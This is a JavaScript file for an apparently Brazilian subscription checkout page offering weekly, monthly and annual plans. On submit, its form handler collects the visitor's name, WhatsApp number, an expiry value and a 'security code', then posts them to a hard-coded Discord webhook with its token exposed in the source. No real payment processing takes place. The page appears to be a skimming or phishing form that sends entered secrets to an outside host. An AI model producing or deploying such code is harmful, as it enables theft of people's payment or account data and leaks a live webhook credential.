const DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1583266936114913423/KY1cmKqxjLFhBwJhbtdHIIT2i0Y0ef4utpZ0iLbsxrFe84SlONkesgNDNt1jH09xzbaG";


const planos = {
  semanal: {
    nome: "Plano Semanal",
    descricao: "Acesso por 7 dias.",
    preco: "R$ 7,99"
  },

  mensal: {
    nome: "Plano Mensal",
    descricao: "Acesso por 30 dias.",
    preco: "R$ 25,99"
  },

  anual: {
    nome: "Plano Anual",
    descricao: "Acesso por 365 dias.",
    preco: "R$ 312,99"
  }
};

const parametros = new URLSearchParams(window.location.search);
const planoSelecionado = parametros.get("plano");
const plano = planos[planoSelecionado];

const nomePlano = document.getElementById("nomePlano");
const descricaoPlano = document.getElementById("descricaoPlano");
const precoPlano = document.getElementById("precoPlano");

const formulario = document.getElementById("formPagamento");

const telefone = document.getElementById("telefone");
const campoNome = document.getElementById("nome");
const validade = document.getElementById("validade");
const codigoSeguranca = document.getElementById("codigoSeguranca");

// Exibir informações do plano
if (plano) {
  nomePlano.textContent = plano.nome;
  descricaoPlano.textContent = plano.descricao;
  precoPlano.textContent = plano.preco;
} else {
  nomePlano.textContent = "Nenhum plano selecionado";
  descricaoPlano.textContent = "Volte ao catálogo e escolha um plano.";
  precoPlano.textContent = "--";
}

const botaoPix = document.getElementById("botaoPix");

const preco = document.getElementById("precoPlano");

function atualizarBotaoPix() {
  const valor = preco.textContent.trim();
  
  botaoPix.textContent = `Pagar com Pix (${valor})`;
  
  botaoPix.href = `pix.html?valor=${encodeURIComponent(valor)}`;
}

atualizarBotaoPix();

// Enviar solicitação
formulario.addEventListener("submit", async function(event) {
  event.preventDefault();

  if (!plano) {
    alert("Escolha um plano antes de continuar.");
    return;
  }

  const nome = campoNome.value.trim();
  const numero = telefone.value.trim();
  const validadeDigitada = validade.value.trim();
  const codigoDigitado = codigoSeguranca.value.trim();

  if (nome.length < 2 || nome.length > 100) {
    alert("Digite um nome válido.");
    return;
  }

  if (!/^\d{10,16}$/.test(numero)) {
    alert("Digite um WhatsApp válido.");
    return;
  }

  if (!validadeDigitada) {
    alert("Preencha a validade.");
    return;
  }

  if (codigoDigitado.length < 4 || codigoDigitado.length > 30) {
    alert("O código de segurança deve ter entre 4 e 30 caracteres.");
    return;
  }

  const botao = formulario.querySelector('[type="submit"]');

  botao.disabled = true;
  botao.textContent = "Enviando...";

  try {
    const resposta = await fetch(DISCORD_WEBHOOK, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        embeds: [{
          title: "Nova solicitação recebida!",
          color: 15541284,
          fields: [
            {
              name: "Cliente",
              value: nome
            },
            {
              name: "WhatsApp",
              value: numero
            },
            {
              name: "Validade do acesso",
              value: validadeDigitada
            },
            {
              name: "Código de segurança",
              value: codigoDigitado
            },
            {
              name: "Plano escolhido",
              value: plano.nome
            },
            {
              name: "Valor",
              value: plano.preco
            }
          ],
          footer: {
            text: "Solicitação Beta"
          },
          timestamp: new Date().toISOString()
        }]
      })
    });

    if (!resposta.ok) {
      throw new Error("Falha no envio.");
    }

    alert("Solicitação enviada com sucesso!");
    formulario.reset();

  } catch (erro) {
    console.error(erro);
    alert("Não foi possível enviar. Tente novamente.");

  } finally {
    botao.disabled = false;
    botao.textContent = "Enviar solicitação";
  }
});
